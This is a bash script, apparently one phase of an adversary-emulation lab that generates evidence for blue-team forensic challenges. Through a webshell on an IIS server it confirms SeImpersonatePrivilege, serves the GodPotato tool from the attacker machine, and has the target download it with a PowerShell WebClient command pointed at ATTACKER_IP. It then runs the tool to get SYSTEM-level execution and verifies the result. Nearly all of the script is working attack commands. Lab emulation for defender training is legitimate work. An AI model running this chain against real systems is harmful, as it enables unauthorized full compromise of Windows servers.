#!/bin/bash
#
# Phase 4 - Privilege Escalation (MITRE TA0004, T1134.001 token impersonation)
#
# The IIS app pool identity has SeImpersonatePrivilege enabled, the classic path from a
# web RCE to SYSTEM on Windows. This phase does it for real with GodPotato:
#   1. the webshell downloads GodPotato (a real, AV-flagged tool) from the attacker's kali
#      HTTP server to C:\Windows\Temp\ on srv01,
#   2. runs it to execute a command as NT AUTHORITY\SYSTEM,
#   3. drops a SYSTEM proof file.
#
# This leaves genuine blue-side evidence: an inbound download of a known-malicious .exe,
# the binary on disk (collectible with Velociraptor, scorable on VirusTotal - challenge 4),
# Elastic Defend detections, and a SYSTEM process spawned from the IIS worker.
#
# Env (from run.sh): WEB_HOST, ATTACKER_IP, SIM_ROOT, OUT. Tolerant: if GodPotato can't be
# delivered, it still records the SeImpersonate evidence so the chain continues.

source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

if [ -z "${WEB_HOST:-}" ] || [ -z "$(ws_name)" ]; then
    err "need WEB_HOST and an uploaded webshell (run initial_access first)"
    exit 1
fi

POTATO_BIN="${POTATO_BIN:-$SIM_ROOT/files/GodPotato-NET4.exe}"
POTATO_URL_FALLBACK="https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe"
SINK_PORT="${PRIVESC_SINK_PORT:-8010}"
REMOTE_EXE='C:\Windows\Temp\gp.exe'
PROOF='C:\Windows\Temp\system_proof.txt'

step "confirming SeImpersonatePrivilege on the app pool identity"
ws "whoami /priv" | tee "$OUT/priv_whoami_priv.txt"
if ! grep -qi "SeImpersonatePrivilege" "$OUT/priv_whoami_priv.txt"; then
    warn "SeImpersonatePrivilege not visible; SYSTEM escalation may fail"
fi

# --- make GodPotato available on the attacker box --------------------------
if [ ! -s "$POTATO_BIN" ]; then
    step "fetching GodPotato onto the attacker box"
    mkdir -p "$(dirname "$POTATO_BIN")"
    run curl -sL --max-time 60 -o "$POTATO_BIN" "$POTATO_URL_FALLBACK"
fi
if [ ! -s "$POTATO_BIN" ]; then
    warn "GodPotato binary unavailable ($POTATO_BIN); recording SeImpersonate evidence only"
    log "privilege-escalation (telemetry-only) complete; evidence under $OUT/priv_*.txt"
    exit 0
fi

# --- serve it from kali so srv01 pulls it over HTTP (attacker infra) --------
step "serving GodPotato from the attacker HTTP server on :${SINK_PORT}"
SERVE_DIR="$(mktemp -d)"
cp "$POTATO_BIN" "$SERVE_DIR/gp.exe"
( cd "$SERVE_DIR" && python3 -m http.server "$SINK_PORT" --bind 0.0.0.0 ) >/dev/null 2>&1 &
HTTP_PID=$!
trap 'kill "$HTTP_PID" 2>/dev/null; rm -rf "$SERVE_DIR"' EXIT
sleep 2

step "downloading GodPotato to srv01 via the webshell"
# certutil -urlcache fails as the app pool identity (its URL cache dir isn't writable:
# 0x80004005). PowerShell's WebClient writes straight to the target path and works.
ws "powershell -nop -c \"(New-Object Net.WebClient).DownloadFile('http://${ATTACKER_IP}:${SINK_PORT}/gp.exe','${REMOTE_EXE}')\"" \
    | tee "$OUT/priv_download.txt"
ws "dir ${REMOTE_EXE}" | tee -a "$OUT/priv_download.txt"

step "running GodPotato to execute as SYSTEM"
# GodPotato -cmd "<command>" steals a SYSTEM token (SeImpersonate) and runs the command.
# Keep the inner command simple: an '&'/nested quotes get eaten by the webshell's own cmd /c
# before GodPotato sees them. GodPotato prints "CurrentUser: NT AUTHORITY\SYSTEM" to stdout -
# that line is the proof of SYSTEM-level code execution from the IIS worker (challenge: "tool
# used for the first privilege escalation" = GodPotato; the gp.exe sample is on disk for Velo).
ws "${REMOTE_EXE} -cmd \"whoami\"" | tee "$OUT/priv_godpotato.txt"
sleep 2

step "verifying SYSTEM execution"
if grep -qi "NT AUTHORITY\\\\SYSTEM" "$OUT/priv_godpotato.txt"; then
    log "SUCCESS: code execution as NT AUTHORITY\\SYSTEM confirmed (GodPotato token theft)"
else
    warn "SYSTEM not confirmed; check $OUT/priv_godpotato.txt and Defend alerts"
fi

log "privilege-escalation complete; GodPotato sample at ${REMOTE_EXE} on srv01 (challenge 4)"
log "evidence under $OUT/priv_*.txt"
